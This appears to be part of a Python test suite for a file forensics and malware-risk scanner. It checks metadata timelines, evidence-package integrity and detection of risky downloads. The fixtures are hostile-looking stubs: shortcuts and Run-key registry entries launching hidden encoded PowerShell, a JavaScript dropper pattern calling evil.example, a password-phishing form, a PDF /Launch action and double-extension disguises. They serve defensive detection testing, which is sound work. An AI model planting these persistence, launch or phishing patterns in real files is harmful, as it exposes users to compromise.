    from PIL import Image as _PILImage
    ex_mixed = os.path.join(tdir, "mixed_exif.jpg")
    _im = _PILImage.new("RGB", (16, 16), "white")
    _ex = _PILImage.Exif()
    _ex[306] = "2023:01:01 00:00:00"
    _ex[36867] = "2024:01:01 10:00:00"
    _ex[36881] = "+08:00"
    _im.save(ex_mixed, exif=_ex)
    rep = analyze_file(ex_mixed)
    check(len([e for e in rep.timeline.get("events", []) if e["source"] == "EXIF"]) == 2
          and any(a["title"] in ("修改时间早于创建时间", "Modified time is earlier than created time") for a in rep.timeline.get("anomalies", [])),
          "时间线：EXIF 一个时间带偏移、另一个不带偏移时仍能比较并检出倒置", str(rep.timeline))
    bad_tz_pdf = os.path.join(tdir, "bad_tz.pdf")
    open(bad_tz_pdf, "wb").write(pdf_src.replace(b"/CreationDate (D:20240101100000)", b"/CreationDate (D:20240101100000+25'00')"))
    rep_badtz = analyze_file(bad_tz_pdf)
    check(any(a["title"] == "元数据时区偏移异常" for a in rep_badtz.timeline.get("anomalies", [])),
          "时间线：PDF 非法时区 +25'00' 被检出", str(rep_badtz.timeline.get("anomalies")))
    clean_pdf_rep = analyze_file(os.path.join(SAMPLES, "clean.pdf"))
    check(not any("Creator" in a["title"] or "软件" in a["title"] for a in clean_pdf_rep.timeline.get("anomalies", [])),
          "时间线：Creator/Producer 仅版本号不同不误报", str(clean_pdf_rep.timeline.get("anomalies")))
    sw_pdf = os.path.join(tdir, "other_sw.pdf")
    open(sw_pdf, "wb").write(pdf_src.replace(b"/Producer (TestGen 1.0)", b"/Producer (OtherTool 2)"))
    rep = analyze_file(sw_pdf)
    swt = [a["title"] for a in rep.timeline.get("anomalies", [])]
    check(rep.verdict == "clean" and "PDF 创建软件与生成器不一致" in swt,
          "时间线：PDF Creator 与 Producer 明显不同仅给 info 线索", f"verdict={rep.verdict} anomalies={swt}")
    # XMP 三个异常同时触发：修改早于创建、默认时间、非法时区
    xmp = ('<?xpacket begin=""?><x:xmpmeta xmlns:x="adobe:ns:meta/">'
           '<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
           '<rdf:Description xmlns:xmp="http://ns.adobe.com/xap/1.0/" '
           'xmp:CreateDate="2024-06-01T12:00:00+08:00" xmp:ModifyDate="2000-01-01T00:00:00Z" '
           'xmp:MetadataDate="2024-06-01T12:00:00+25:00" xmp:CreatorTool="ToolA"/>'
           '</rdf:RDF></x:xmpmeta><?xpacket end="w"?>')
    pinfo = _PngInfo.PngInfo()
    pinfo.add_itxt("XML:com.adobe.xmp", xmp)
    xpng = os.path.join(tdir, "xmp.png")
    _Image.new("RGB", (24, 24), (10, 20, 30)).save(xpng, pnginfo=pinfo)
    rep = analyze_file(xpng)
    xt = [a["title"] for a in rep.timeline.get("anomalies", [])]
    check(rep.verdict == "warn" and "修改时间早于创建时间" in xt and "元数据时间为典型默认值或已被清零" in xt and "元数据时区偏移异常" in xt,
          "时间线：XMP 修改早于创建/默认时间/非法时区均检出", f"anomalies={xt} events={rep.timeline.get('events')}")
    check(any(e["source"] == "XMP" for e in rep.timeline.get("events", [])),
          "时间线：XMP 事件被解析", str(rep.timeline.get("events")))
    docrep = analyze_file(os.path.join(SAMPLES, "normal.docx"))
    check(any(e["source"] == "Office" and "创建" in e["label"] for e in docrep.timeline["events"]) and any(e["source"] == "Office" and "修改" in e["label"] for e in docrep.timeline["events"]),
          "时间线：Office core.xml 创建/修改时间事件", str(docrep.timeline["events"]))
    mp4rep = analyze_file(os.path.join(SAMPLES, "video_ok.mp4"))
    check(any(e["source"] == "MP4 mvhd" and "创建" in e["label"] for e in mp4rep.timeline["events"]) and any(e["source"] == "MP4 mvhd" and "修改" in e["label"] for e in mp4rep.timeline["events"]),
          "时间线：MP4 mvhd 创建/修改时间事件", str(mp4rep.timeline["events"]))
    # 修订号回退（依赖历史台账中的上一次 revision）
    revdir = os.path.join(tdir, "rev_hist")
    os.makedirs(revdir)
    revfile = os.path.join(revdir, "report.docx")
    def _set_docx_rev(src, dst, rev):
        with _zipfile.ZipFile(src) as zi, _zipfile.ZipFile(dst, "w") as zo:
            for item in zi.infolist():
                data = zi.read(item)
                if item.filename == "docProps/core.xml":
                    data = _re.sub(rb"<cp:revision>\d+</cp:revision>", f"<cp:revision>{rev}</cp:revision>".encode(), data)
                zo.writestr(item, data)
    _set_docx_rev(os.path.join(SAMPLES, "normal.docx"), revfile, 8)
    cfg_rev = os.path.join(tmpdir, "cfg_rev")
    old_cfg_env = os.environ.get("FILETRUTH_CONFIG_DIR")
    os.environ["FILETRUTH_CONFIG_DIR"] = cfg_rev
    try:
        from filetruth import history as _hist
        _hist.record_scan(revdir, workers=1)
        _set_docx_rev(os.path.join(SAMPLES, "normal.docx"), revfile, 3)
        rep = analyze_file(revfile)
        rt = [a["title"] for a in rep.timeline.get("anomalies", [])]
        check(rep.verdict == "warn" and "修订版本号回退" in rt,
              "时间线：Office revision 从历史台账回退被检出", f"verdict={rep.verdict} anomalies={rt} rev={rep.timeline.get('revision')}")
    finally:
        if old_cfg_env is None:
            os.environ.pop("FILETRUTH_CONFIG_DIR", None)
        else:
            os.environ["FILETRUTH_CONFIG_DIR"] = old_cfg_env

    # --- .ftcase 证据包 ---
    splice = os.path.join(SAMPLES, "splice_screenshot.jpg")
    case_path = os.path.join(tmpdir, "evidence.ftcase")
    cinfo = _case.create_case(splice, case_path)
    arts = {a["name"] for a in cinfo["artifacts"]}
    check(cinfo["verdict"] == "warn" and {"report.json", "report.html", "heatmap.png", "ela.png", "jpeg_ghost.png"}.issubset(arts) and len(cinfo["package_sha256"]) == 64,
          "create_case 生成证据包并包含报告/热力图/ELA/Ghost", str(sorted(arts)))
    with _zipfile.ZipFile(case_path) as _zf:
        c_json = json.loads(_zf.read("report.json").decode("utf-8"))
        c_manifest = json.loads(_zf.read("manifest.json").decode("utf-8"))
    check(c_json.get("verdict") == "warn" and c_manifest.get("content_sha256") == cinfo["content_sha256"] and c_manifest.get("target", {}).get("hashes", {}).get("sha256") == cinfo["target"]["hashes"]["sha256"],
          "证据包 report.json 与 manifest 摘要/目标哈希一致")
    vres = _case.verify_case(case_path, original_path=splice)
    check(vres["valid"] and vres["original_check"]["match"] and vres["package_sha256"] == cinfo["package_sha256"],
          "verify_case 复验有效并匹配原文件", str(vres.get("errors")))
    vbad = _case.verify_case(case_path, original_path=os.path.join(SAMPLES, "clean.png"))
    check(not vbad["original_check"]["match"], "verify_case --original 传入不同文件时标记不匹配")
    def _rewrite_case(src, dst, mutate):
        with _zipfile.ZipFile(src) as zi, _zipfile.ZipFile(dst, "w") as zo:
            for item in zi.infolist():
                data = zi.read(item)
                data = mutate(item.filename, data)
                if data is not None:
                    zo.writestr(item, data)
    tamper_case = os.path.join(tmpdir, "tamper.ftcase")
    def _tamper_html(name, data):
        if name == "report.html":
            b = data.replace(b"FileTruth", b"FileTrutX", 1)
            return b if b != data else data + b" "
        return data
    _rewrite_case(case_path, tamper_case, _tamper_html)
    vres = _case.verify_case(tamper_case)
    check(not vres["valid"] and any("哈希不匹配" in e for e in vres["errors"]) and vres["package_sha256"] != cinfo["package_sha256"],
          "verify_case 检出等长篡改 report.html（哈希不匹配）", str(vres["errors"]))
    extra_case = os.path.join(tmpdir, "extra.ftcase")
    _rewrite_case(case_path, extra_case, lambda n, d: d)
    with _zipfile.ZipFile(extra_case, "a") as _za:
        _za.writestr("extra.txt", "not declared")
    vres = _case.verify_case(extra_case)
    check(not vres["valid"] and any("未在清单" in e for e in vres["errors"]), "verify_case 检出清单外新增文件", str(vres["errors"]))
    missing_case = os.path.join(tmpdir, "missing.ftcase")
    _rewrite_case(case_path, missing_case, lambda n, d: None if n == "ela.png" else d)
    vres = _case.verify_case(missing_case)
    check(not vres["valid"] and any("缺少" in e for e in vres["errors"]), "verify_case 检出缺失声明文件", str(vres["errors"]))
    badver_case = os.path.join(tmpdir, "badver.ftcase")
    with _zipfile.ZipFile(badver_case, "w") as _zb:
        _zb.writestr("manifest.json", json.dumps({"format": "ftcase", "version": "abc",
                                                  "artifacts": [{"name": "report.json", "size": "oops", "sha256": "x"}]}))
    vres = _case.verify_case(badver_case)
    check(not vres["valid"] and any("版本字段无效" in e for e in vres["errors"]) and any("缺少声明的文件" in e for e in vres["errors"]),
          "verify_case 对畸形 version / artifact size 返回错误而不崩溃", str(vres["errors"]))
    cp = run("--case-verify", badver_case, "--json")
    badver_json_ok = False
    try:
        bj = json.loads(cp.stdout.decode("utf-8"))
        badver_json_ok = bj.get("valid") is False and cp.returncode == 2
    except Exception:
        pass
    check(badver_json_ok, "CLI --case-verify --json 对畸形清单输出合法 JSON", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    def _make_version_case(ver, tag):
        dst = os.path.join(tmpdir, f"ver_{tag}.ftcase")
        def _mut_ver(name, data):
            if name != "manifest.json":
                return data
            m = json.loads(data.decode("utf-8"))
            if ver is None:
                m.pop("version", None)
            else:
                m["version"] = ver
            m["content_sha256"] = _case._canonical_content(m)
            return json.dumps(m, ensure_ascii=False, indent=2).encode("utf-8")
        _rewrite_case(case_path, dst, _mut_ver)
        return dst
    v0_case = _make_version_case(0, "zero")
    vneg_case = _make_version_case(-3, "neg")
    vmiss_case = _make_version_case(None, "missing")
    vfut_case = _make_version_case(2, "future")
    for label, pth, expected in (
        ("version=0", v0_case, "版本字段无效"),
        ("version=-3", vneg_case, "版本字段无效"),
        ("version 缺失", vmiss_case, "版本字段无效"),
        ("version=2", vfut_case, "版本高于"),
    ):
        rv = _case.verify_case(pth)
        check(not rv["valid"] and any(expected in e for e in rv["errors"]),
              f"verify_case 拒绝非法证据包版本（{label}）", str(rv["errors"]))
    cp = run("--case-verify", v0_case, "--json")
    v0_json_ok = False
    try:
        v0j = json.loads(cp.stdout.decode("utf-8"))
        v0_json_ok = cp.returncode == 2 and v0j.get("valid") is False and any("版本" in e for e in v0j.get("errors", []))
    except Exception:
        pass
    check(v0_json_ok, "CLI --case-verify 对 version=0 返回 rc 2 且 JSON valid=false", f"rc={cp.returncode} out={cp.stdout[:200]!r}")
    cp = run("--case-create", splice, "-o", os.path.join(tmpdir, "cli.ftcase"))
    co = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "证据包已生成" in co and os.path.isfile(os.path.join(tmpdir, "cli.ftcase")),
          "CLI --case-create 生成证据包", f"rc={cp.returncode} out={co[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--case-verify", os.path.join(tmpdir, "cli.ftcase"), "--original", splice)
    check(cp.returncode == 0 and "复验通过" in cp.stdout.decode("utf-8", "replace"),
          "CLI --case-verify --original 复验通过", f"rc={cp.returncode} out={cp.stdout[:300]!r} err={cp.stderr[:200]!r}")
    cp = run("--case-verify", tamper_case)
    check(cp.returncode == 2, "CLI --case-verify 篡改证据包 -> rc 2", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--case-verify", os.path.join(tmpdir, "not_here.ftcase"))
    check(cp.returncode == 3, "CLI --case-verify 文件不存在 -> rc 3", f"rc={cp.returncode}")
    cp = run("--case-create", splice)
    check(cp.returncode == 3, "CLI --case-create 缺少 -o -> rc 3", f"rc={cp.returncode}")
    before_splice = open(splice, "rb").read()
    cp = run("--case-create", splice, "-o", splice)
    check(cp.returncode == 3 and open(splice, "rb").read() == before_splice, "CLI --case-create 输出与输入相同 -> rc 3 且不覆盖", f"rc={cp.returncode}")

    # --- ELA / JPEG Ghost 线索图 ---
    maps_dir = os.path.join(tmpdir, "maps")
    maps = _shot.render_forensic_maps(splice, maps_dir)
    check(all(os.path.isfile(maps[k]) and os.path.getsize(maps[k]) > 0 for k in ("ela_path", "ghost_path")),
          "render_forensic_maps 生成 ela.png 与 jpeg_ghost.png", str(maps))
    check(50 <= maps["ela"]["quality"] <= 95 and 50 <= maps["jpeg_ghost"]["best_quality"] <= 95 and maps["ela"]["mean_error"] >= 0,
          "ELA / JPEG Ghost 质量与误差统计在合理范围", str(maps))
    rep = analyze_file(splice)
    fkeys = [f.title for f in rep.findings]
    facts_txt = " | ".join(f"{k}:{v}" for k, v in dict(rep.facts).items())
    check("ELA / JPEG Ghost 双压缩线索已计算" in fkeys and "ELA 重压缩误差" in facts_txt and "JPEG Ghost 估计质量" in facts_txt,
          "图片分析自动附带 ELA / JPEG Ghost 线索事实", facts_txt[:300])
    check(any("不能单独证明" in (f.detail or "") or "线索" in (f.title or "") for f in rep.findings if "ELA" in (f.title or "")),
          "ELA / JPEG Ghost 明确标注仅为调查线索")
    cp = run("--forensic-maps", os.path.join(tmpdir, "maps_cli"), splice)
    check(cp.returncode == 1 and os.path.isfile(os.path.join(tmpdir, "maps_cli", "ela.png")) and os.path.isfile(os.path.join(tmpdir, "maps_cli", "jpeg_ghost.png")),
          "CLI --forensic-maps 导出三张线索图（可疑图片 rc 1）", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--forensic-maps", os.path.join(tmpdir, "maps_bad"), os.path.join(SAMPLES, "notes.txt"))
    check(cp.returncode == 3, "CLI --forensic-maps 非图片 -> rc 3", f"rc={cp.returncode}")
    maps_conflict = os.path.join(tmpdir, "maps_conflict")
    os.makedirs(maps_conflict)
    ela_input = os.path.join(maps_conflict, "ela.png")
    shutil.copyfile(splice, ela_input)
    before_ela_input = open(ela_input, "rb").read()
    cp = run("--forensic-maps", maps_conflict, ela_input)
    check(cp.returncode == 3 and open(ela_input, "rb").read() == before_ela_input,
          "CLI --forensic-maps 目标 ela.png 即输入图片 -> rc 3 且不覆盖", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    _maps_raised = False
    try:
        _shot.render_forensic_maps(ela_input, maps_conflict)
    except ValueError:
        _maps_raised = True
    check(_maps_raised and open(ela_input, "rb").read() == before_ela_input,
          "render_forensic_maps 直接调用也拒绝覆盖输入图片", f"raised={_maps_raised}")
    ghost_conflict = os.path.join(tmpdir, "maps_ghost_conflict")
    os.makedirs(ghost_conflict)
    ghost_input = os.path.join(ghost_conflict, "jpeg_ghost.png")
    shutil.copyfile(splice, ghost_input)
    before_ghost_input = open(ghost_input, "rb").read()
    cp = run("--forensic-maps", ghost_conflict, ghost_input)
    check(cp.returncode == 3 and open(ghost_input, "rb").read() == before_ghost_input,
          "CLI --forensic-maps 目标 jpeg_ghost.png 即输入图片 -> rc 3 且不覆盖", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    maps_existing = os.path.join(tmpdir, "maps_existing")
    os.makedirs(maps_existing)
    old_ela = os.path.join(maps_existing, "ela.png")
    old_ghost = os.path.join(maps_existing, "jpeg_ghost.png")
    with open(old_ela, "wb") as f:
        f.write(b"keep old ela")
    with open(old_ghost, "wb") as f:
        f.write(b"keep old ghost")
    cp = run("--forensic-maps", maps_existing, splice)
    check(cp.returncode == 1 and open(old_ela, "rb").read() == b"keep old ela"
          and open(old_ghost, "rb").read() == b"keep old ghost"
          and os.path.isfile(os.path.join(maps_existing, "ela_1.png"))
          and os.path.isfile(os.path.join(maps_existing, "jpeg_ghost_1.png")),
          "CLI --forensic-maps 不覆盖目录内已有同名无关文件，自动换名写出",
          f"rc={cp.returncode} files={os.listdir(maps_existing)} err={cp.stderr[:200]!r}")

    # --- 下载文件风险体检 ---
    rdir = os.path.join(tmpdir, "risky")
    os.makedirs(rdir)
    def _mk(name, data):
        p = os.path.join(rdir, name)
        with open(p, "wb") as f:
            f.write(data)
        return p
    def _lnk_bytes(flags, target="", args="", unicode=True):
        import struct as _st
        hdr = bytearray(76)
        hdr[:4] = _st.pack("<I", 0x4C)
        hdr[4:20] = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
        hdr[20:24] = _st.pack("<I", flags)
        out = bytes(hdr)
        for present, txt in ((4, ""), (8, target), (16, ""), (32, args), (64, "")):
            if flags & present:
                if unicode:
                    out += _st.pack("<H", len(txt)) + txt.encode("utf-16-le")
                else:
                    out += _st.pack("<H", len(txt)) + txt.encode("latin-1")
        return out
    p = _mk("bad.lnk", _lnk_bytes(0x80 | 0x8 | 0x20, "C:\\Windows\\System32\\cmd.exe", "/c powershell -enc AAAA"))
    rep = analyze_file(p)
    check(rep.kind == "lnk" and rep.verdict == "danger" and "快捷方式指向高风险命令或脚本" in titles(rep),
          ".lnk 指向 cmd + powershell -enc 判为高危", f"kind={rep.kind} verdict={rep.verdict} {titles(rep)}")
    p = _mk("ok.lnk", _lnk_bytes(0x80 | 0x8, "C:\\Program Files\\App\\app.exe", ""))
    rep = analyze_file(p)
    check(rep.kind == "lnk" and rep.verdict == "clean", ".lnk 普通程序快捷方式判为未见异常", f"verdict={rep.verdict} {titles(rep)}")
    def _lnk_linkinfo(local_path, rel_path, args):
        import struct as _st
        hdr = bytearray(76)
        _st.pack_into("<I", hdr, 0, 0x4C)
        hdr[4:20] = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
        _st.pack_into("<I", hdr, 20, 0x2 | 0x8 | 0x20 | 0x80)
        _st.pack_into("<I", hdr, 60, 1)
        local_b = local_path.encode("ascii") + b"\x00"
        suffix_b = b"\x00"
        vol = b"\x10\x00\x00\x00\x03" + b"\x00" * 11
        lb_off = 0x24 + len(vol)
        suf_off = lb_off + len(local_b)
        lbu_off = suf_off + len(suffix_b)
        lbu = local_path.encode("utf-16-le") + b"\x00\x00"
        sufu_off = lbu_off + len(lbu)
        body = vol + local_b + suffix_b + lbu + b"\x00\x00"
        li_hdr = _st.pack("<IIIIIIIII", 0x24 + len(body), 0x24, 1, 0x24, lb_off, 0, suf_off, lbu_off, sufu_off)
        strdata = _st.pack("<H", len(rel_path)) + rel_path.encode("utf-16-le")
        strdata += _st.pack("<H", len(args)) + args.encode("utf-16-le")
        strdata += _st.pack("<H", 0) * 3
        return bytes(hdr) + li_hdr + body + strdata
    p = _mk("linkinfo.lnk", _lnk_linkinfo("C:\\Windows\\System32\\cmd.exe", "..\\..\\Windows\\System32\\cmd.exe", "/c powershell -w hidden -enc AAAA"))
    rep = analyze_file(p)
    check(rep.kind == "lnk" and rep.verdict == "danger"
          and any(k == "快捷方式目标" and v == "C:\\Windows\\System32\\cmd.exe" for k, v in rep.facts),
          "LNK 同时含 LinkInfo 与相对路径时优先显示绝对目标路径", f"verdict={rep.verdict} facts={rep.facts[:3]}")
    p = _mk("bad.url", b"[InternetShortcut]\nURL=javascript:alert(1)\n")
    rep = analyze_file(p)
    check(rep.kind == "url" and rep.verdict == "danger", ".url 使用 javascript: 协议判为高危", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("short.url", b"[InternetShortcut]\nURL=https://bit.ly/abc\n")
    rep = analyze_file(p)
    check(rep.kind == "url" and rep.verdict == "warn", ".url 短链接判为可疑", f"{rep.verdict} {titles(rep)}")
    p = _mk("ok.url", b"[InternetShortcut]\nURL=https://example.com/\n")
    rep = analyze_file(p)
    check(rep.kind == "url" and rep.verdict == "clean", ".url 普通网址判为未见异常", f"{rep.verdict} {titles(rep)}")
    p = _mk("bad.reg", b"Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"x\"=\"powershell -w hidden -enc AAAA\"\r\n")
    rep = analyze_file(p)
    check(rep.kind == "reg" and rep.verdict == "danger", ".reg 写入 Run 隐藏命令判为高危", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("ok.reg", b"Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Demo]\r\n\"Color\"=\"blue\"\r\n")
    rep = analyze_file(p)
    check(rep.kind == "reg" and rep.verdict == "clean", ".reg 普通注册表配置判为未见异常", f"{rep.verdict} {titles(rep)}")
    p = _mk("bad.js", b'var s=new ActiveXObject("WScript.Shell"); var u="https://evil.example/x"; var b="' + b"A" * 100 + b'"; eval(atob(b));')
    rep = analyze_file(p)
    check(rep.kind == "script" and rep.verdict == "danger" and "脚本疑似具备恶意下载/执行特征" in titles(rep),
          ".js 含 ActiveX/外链/长 Base64/eval 判为高危", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("benign.js", b"function add(a, b) { return a + b; }\nconsole.log(add(1, 2));\n")
    rep = analyze_file(p)
    check(rep.kind == "script" and rep.verdict != "danger", ".js 普通脚本不误判高危", f"{rep.verdict} {titles(rep)}")
    p = _mk("page.hta", b"<html><script>var x=1;</script></html>")
    rep = analyze_file(p)
    check(rep.kind == "hta" and rep.verdict in ("warn", "danger") and "HTML 应用程序 (.hta) 可执行脚本" in titles(rep),
          ".hta 提示可执行脚本风险", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("bad.html", b'<html><form action="https://evil.example/login"><input name=pwd></form><script>eval(atob("AAAA"))</script></html>')
    rep = analyze_file(p)
    check(rep.kind == "html" and rep.verdict == "danger", ".html 含外发登录表单/eval 判为高危", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("ok.html", b'<!doctype html><html><head><title>Hello</title></head><body><h1>Hello</h1></body></html>')
    rep = analyze_file(p)
    check(rep.kind == "html" and rep.verdict == "clean", ".html 普通静态页面判为未见异常", f"{rep.verdict} {titles(rep)}")
    p = _mk("invoice.pdf", b'<html><body><form action="https://evil.example/login"><input name="pwd"></form></body></html>')
    rep = analyze_file(p)
    check(rep.kind == "html" and rep.verdict == "danger" and "网页文件包含高风险表单提交" in titles(rep)
          and "扩展名与实际内容不符" in titles(rep),
          "HTML 外发表单伪装成 .pdf 仍判高危并保留扩展名不符告警", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("order.pdf", b"[InternetShortcut]\nURL=javascript:alert(1)\n")
    rep = analyze_file(p)
    check(rep.kind == "url" and rep.verdict == "danger" and "快捷方式 URL 指向高风险地址" in titles(rep)
          and "扩展名与实际内容不符" in titles(rep),
          "[InternetShortcut] 伪装成 .pdf 仍判高危并保留扩展名不符告警", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("settings.txt", b'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"x"="powershell -w hidden -enc AAAA"\r\n')
    rep = analyze_file(p)
    check(rep.kind == "reg" and rep.verdict == "danger" and "注册表脚本包含高风险修改" in titles(rep)
          and "扩展名与实际内容不符" in titles(rep),
          "注册表脚本伪装成 .txt 仍判高危并保留扩展名不符告警", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("invoice.pdf.js", b"var x = 1;\n")
    rep = analyze_file(p)
    check(rep.verdict == "danger" and "文件名使用双扩展名伪装" in titles(rep), "双扩展名 invoice.pdf.js 判为高危", f"{rep.verdict} {titles(rep)}")
    _u16_cases = [
        ("u16.reg", 'Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"x"="powershell -w hidden -enc AAAA"\r\n'.encode("utf-16-le"), "reg", "danger"),
        ("u16.url", b"[InternetShortcut]\r\nURL=javascript:alert(1)\r\n".decode("ascii").encode("utf-16-le"), "url", "danger"),
        ("u16.html", b'<html><form action="https://evil.example/x"></form><script>eval(atob("AAAA"))</script></html>'.decode("ascii").encode("utf-16-le"), "html", "danger"),
        ("u16.js", b'var s=new ActiveXObject("WScript.Shell"); eval(atob("AAAA"));'.decode("ascii").encode("utf-16-le"), "script", "warn"),
    ]
    _u16_ok = True
    _u16_detail = []
    for _nm, _raw0, _ek, _ev in _u16_cases:
        for _pref, _bytes in (("bom", b"\xff\xfe" + _raw0), ("nobom", _raw0)):
            _rp = analyze_file(_mk(_pref + "_" + _nm, _bytes))
            _u16_detail.append((_pref + "_" + _nm, _rp.kind, _rp.verdict))
            if _rp.kind != _ek or _rp.verdict != _ev:
                _u16_ok = False
        _bp = analyze_file(_mk("be_" + _nm, b"\xfe\xff" + _raw0.decode("utf-16-le").encode("utf-16-be")))
        if _bp.kind != _ek or _bp.verdict != _ev:
            _u16_ok = False
    check(_u16_ok, "UTF-16 LE（带/不带 BOM）与 BE 的 .reg/.url/.html/.js 均能识别为对应类型并判高危", str(_u16_detail))
    # ISO9660 镜像含可执行文件
    import struct as _st2
    def _iso_rec(lba, length, flags, name):
        nb = name if isinstance(name, bytes) else name.encode("ascii")
        rl = (33 + len(nb) + 1) // 2 * 2
        rec = bytearray(rl)
        rec[0] = rl
        rec[2:6] = _st2.pack("<I", lba)
        rec[6:10] = _st2.pack(">I", lba)
        rec[10:14] = _st2.pack("<I", length)
        rec[14:18] = _st2.pack(">I", length)
        rec[25] = flags
        rec[32] = len(nb)
        rec[33:33 + len(nb)] = nb
        return rec
    pvd = bytearray(2048)
    pvd[0] = 1
    pvd[1:6] = b"CD001"
    pvd[6] = 1
    rootrec = _iso_rec(18, 2048, 2, b"\x00")
    pvd[156:156 + len(rootrec)] = rootrec
    dirdata = bytearray(2048)
    fdir = _iso_rec(19, 100, 0, "EVIL.EXE;1")
    dirdata[:len(fdir)] = fdir
    img = bytearray(32768 + 2048 + 2048 + 100)
    img[32768:32768 + 2048] = pvd
    img[32768 + 4096:32768 + 4096 + 2048] = dirdata
    p = _mk("evil.iso", bytes(img))
    rep = analyze_file(p)
    ftxt = " | ".join(f"{k}:{v}" for k, v in dict(rep.facts).items())
    check(rep.kind == "diskimage" and rep.verdict == "warn" and "EVIL.EXE" in ftxt and "光盘镜像内含可执行或脚本文件" in titles(rep),
          ".iso 镜像解析目录并提示内含可执行文件", f"{rep.kind} {rep.verdict} {titles(rep)} facts={ftxt[:200]}")
    p = _mk("fake.img", b"not an iso image" * 20)
    rep = analyze_file(p)
    check(rep.kind == "diskimage" and rep.verdict == "warn", "非 ISO 的 .img 镜像给出容器类可疑提示", f"{rep.kind} {rep.verdict} {titles(rep)}")

    # --- 第二轮对抗审计回归：嗅探 / PDF / 输出保护 / 证据包 / 视频帧 / 元数据 ---
    print("== 第二轮对抗回归用例 ==")
    from filetruth import batch as _fbatch, case as _fcase, video_frames as _vf2, image_check as _fic, pdf_check as _fpdf
    from filetruth.model import Report as _FReport
    import io as _io
    import struct as _st3
    import zipfile as _zipfile
    import zlib as _zlib
    p = _mk("manual.md", b"## Tutorial\n```html\n<form action=\"https://example.com/login\">x</form>\n```\n")
    rep = analyze_file(p)
    check(rep.kind == "text" and rep.verdict != "danger" and "网页" not in titles(rep),
          "Markdown 代码块中的 HTML 表单片段不被误判为高风险网页", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("tool.py", b'HTML = "<html><body><script>eval(atob(\'AAAA\'))</script></body></html>"\n')
    rep = analyze_file(p)
    check(rep.kind == "text" and rep.verdict != "danger", "Python 源码中的 HTML 字符串不被误判为网页", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("table.csv", b"name,note\na,<html><body>x</body></html>\n")
    rep = analyze_file(p)
    check(rep.kind == "text" and rep.verdict != "danger", "CSV 中含 HTML 片段不被误判为网页", f"{rep.kind} {rep.verdict} {titles(rep)}")
    p = _mk("readme_ftyp.txt", b"MP4 ftyp box header notes\n" * 4)
    rep = analyze_file(p)
    check(rep.kind == "text" and rep.verdict != "danger", "普通文本中出现 ftyp 字样不被误判为 MP4 高危", f"{rep.kind} {rep.verdict} {titles(rep)}")
    def _mk_basic_pdf(title_bytes, extra=b""):
        return (b"%PDF-1.4\n1 0 obj\n<< /Title (" + title_bytes + b") >>\nendobj\n" + extra +
                b"2 0 obj\n<< /Length 4 >>\nstream\ndata\nendstream\nendobj\n%%EOF\n")
    p = _mk("title_false_positive.pdf", _mk_basic_pdf(b"Quarterly Report %%EOF and /JavaScript text"))
    rep = analyze_file(p)
    check(rep.kind == "pdf" and rep.verdict == "clean" and "JavaScript" not in titles(rep) and "多次保存" not in titles(rep),
          "PDF 标题字符串中的 %%EOF 与 /JavaScript 不触发误报", f"{rep.verdict} {titles(rep)}")
    _pdf_extra = b"3 0 obj\n<< /OpenAction << /S /Launch /F (calc.exe) >> >>\nendobj\n%%EOF\n"
    p = _mk("hidden_launch.pdf", _mk_basic_pdf(b"Test stream\n)", _pdf_extra))
    rep = analyze_file(p)
    check(rep.kind == "pdf" and rep.verdict == "danger" and "/Launch" in titles(rep) and "OpenAction" in titles(rep)
          and "多次保存" in titles(rep),
          "PDF 字符串中的 stream 不吞掉后续真实流，/Launch 与增量 %%EOF 仍检出", f"{rep.verdict} {titles(rep)}")
    # CLI 多输出路径冲突与输入目录内跳过文件保护
    same_out = os.path.join(tmpdir, "ft_same_output.out")
    with open(same_out, "wb") as f:
        f.write(b"KEEP-OLD")
    cp = run("--html", same_out, "--csv", same_out, os.path.join("samples", "clean.png"))
    check(cp.returncode == 3 and open(same_out, "rb").read() == b"KEEP-OLD" and "冲突" in cp.stderr.decode("utf-8", "replace"),
          "CLI --html 与 --csv 同路径 -> rc 3 且不覆盖已有文件", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    maps_collide = os.path.join(tmpdir, "ft_maps_collide")
    os.makedirs(maps_collide)
    cp = run("--forensic-maps", maps_collide, "--html", os.path.join(maps_collide, "ela.png"),
             os.path.join("samples", "splice_screenshot.jpg"))
    check(cp.returncode == 3 and not os.path.exists(os.path.join(maps_collide, "ela.png")) and not os.listdir(maps_collide),
          "CLI --forensic-maps 与 --html 目标 ela.png 冲突 -> rc 3 且不写出", f"rc={cp.returncode} files={os.listdir(maps_collide)} err={cp.stderr[:200]!r}")
    skip_a = os.path.join(tmpdir, "ft_skip_a")
    skip_b = os.path.join(tmpdir, "ft_skip_b")
    os.makedirs(os.path.join(skip_a, ".git"))
    os.makedirs(skip_b)
